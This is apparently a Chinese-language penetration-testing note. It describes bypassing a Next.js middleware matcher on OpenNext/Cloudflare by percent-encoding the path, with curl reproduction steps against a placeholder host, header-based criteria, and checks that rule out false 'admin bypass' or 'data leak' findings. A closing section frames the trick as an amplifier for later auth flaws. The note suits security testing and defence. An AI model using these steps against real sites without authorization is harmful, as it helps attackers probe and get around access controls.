# Next.js middleware matcher 被 %XX 百分号编码绕过：守卫从边缘降级为页面层（含"假绕过"判据）

## 前置条件
- 目标为 Next.js（App Router）部署在 OpenNext / Cloudflare 之上（响应头带 `x-opennext: 1`、`x-pathname`）
- 零账号 / 零 Cookie / 零 Authorization
- curl 必须 **`--path-as-is`**（否则客户端会把 `%61` 归一化成 `a`，测试直接失效）+ `--noproxy '*'`

## 核心机制
middleware 的 matcher 按**原始未解码的 URL 串**匹配；路径里出现任意 `%XX` 时 matcher 不命中 → 请求绕过 middleware，直接落到 OpenNext 应用层 SSR 渲染链（页面级守卫仍需自行通过）。

## 复现步骤（四发判定，缺一不可）

### ① 基线：普通路径走 middleware
```bash
curl -sS --path-as-is --noproxy '*' -D - -o /dev/null "https://<HOST>/admin/orders"
```
期望：`HTTP/2 307`、**`Content-Length: 0`**、`Location: /sign-in?callbackUrl=%2Fadmin%2Forders`，
且**无** `x-pathname` / **无** `x-opennext` / 无 `set-cookie` / 无 `cache-control`。
→ 0 字节 + 干净头 = middleware 在拦。

### ② 命题：同一路径加编码，响应头集合完全变化
```bash
curl -sS --path-as-is --noproxy '*' -D - -o enc.body "https://<HOST>/%61dmin/orders"
```
期望（本例）：`HTTP/2 307`、**102001B**、`x-pathname: /%61dmin/orders`、`x-opennext: 1`、`set-cookie: NEXT_LOCALE=zh`、`cache-control: public, s-maxage=3600, stale-while-revalidate=14400`、`cdn-cache-control` / `cloudflare-cdn-cache-control` 同值、`vary: rsc, next-router-state-tree, next-router-prefetch, next-router-segment-prefetch`（**不含 Cookie**）。
判据：同一路径从 0 字节变 100KB+ 应用壳，且出现 `x-opennext`/`x-pathname` → matcher 未命中，已落到应用层。

### ③ 关键：页面级守卫是否仍然在位
```bash
curl -sS --path-as-is --noproxy '*' -D - -o role.body "https://<HOST>/%61dmin/roles"
```
本例：`307`、68349B、`Location: /sign-in`，body 的 flight 数据同时含
`digest "NEXT_REDIRECT;replace;/sign-in;307;"` 与 `"NEXT_REDIRECT;replace;/admin/no-permission;307;"`。
→ 未登录跳 `/sign-in`、非管理员跳 `/admin/no-permission`，页面级双层守卫仍在。
**因此只能定性为"守卫层降级为单一页面层"的纵深缺陷，不能写成"后台被绕过"。**

### ④ 决定性证伪：壳里的 /admin 字典来自全局 bundle，与 admin 路由无关
```bash
curl -sS --path-as-is --noproxy '*' -D - -o r1.body "https://<HOST>/%61dmin-nonexist-9f3a2"
curl -sS --path-as-is --noproxy '*' -D - -o r2.body "https://<HOST>/zzq-nonexist-9f3a2"
```
本例：随机路径同样 404 / ≈102KB / `x-opennext: 1`，body 中的 14 条 `/admin/*` 导航项与后台 i18n 字典（用户/角色/权限/积分/订单/订阅/API 密钥）与 `/admin/*` 页面**逐字节相同**（归一化路径反射后 `main_navs→messages` 段 4031 字符，md5 均 `5c15399b6596be65c7cac1c8ffe0d5be`）。
→ 结论：该字典是站点全局 messages bundle，**任何非法路径都会下发**，不是 admin 数据泄露。必须做这一步，否则会把"全局文案"误报成"后台信息泄露"。

### ⑤ 全站验证（可选，证明是平台级而非 admin 专属）
```bash
curl -sS --path-as-is --noproxy '*' -D - -o set.body "https://<HOST>/%73ettings/profile"
```
本例：200、153698B、`x-opennext: 1`、`cache-control: public, s-maxage=3600`，渲染出完整 ConsoleLayout + 设置侧栏 + i18n，但全文零 userId、零 `"user"` 对象值、零 email 值、无 getSession 调用 → 匿名空壳。

## 判据汇总
| 现象 | 结论 |
|---|---|
| 普通路径 307/0B，无 x-opennext | middleware 生效（基线） |
| 编码路径 307/100KB+，带 x-opennext/x-pathname | matcher 未命中，落到应用层 |
| 编码路径最终 307 → /sign-in 或 /admin/no-permission | 页面级守卫仍在，**不构成越权** |
| 任意随机路径同样 100KB 且 admin 字典逐字节相同 | 字典来自全局 bundle，**不构成泄露** |

## 失败时的常见原因
- **漏 `--path-as-is`**：curl 把 `%61` 归一化成 `a`，全部命中 middleware，得到"不可绕过"的假阴性。
- 只看状态码：两发都是 307，必须比 `Content-Length` 与响应头集合（`x-opennext`/`x-pathname`/`cache-control`/`vary`）。
- 把 100KB 错误壳里的 i18n 字典当业务数据：必须做 ④ 的随机路径对照 + 段 md5 比对。
- 目标不是 OpenNext（无 `x-opennext`）：matcher 行为可能不同，先做 ① 的头基线再投入。
- 带 Cookie 测试会污染对照（服务端可能提前渲染），全程零 Cookie。

## 后续利用
该原语的价值是"把边缘守卫降级为单层页面守卫"，适合：
1. 观察页面级守卫的实现（跳转目标、digest、权限分支）；
2. 确认哪些路径在应用层被真实渲染（响应头 + 字节数差异）；
3. 作为后续认证缺陷的放大器 —— 只有先拿到页面级守卫的绕过（会话/权限），本降级才变成实际越权。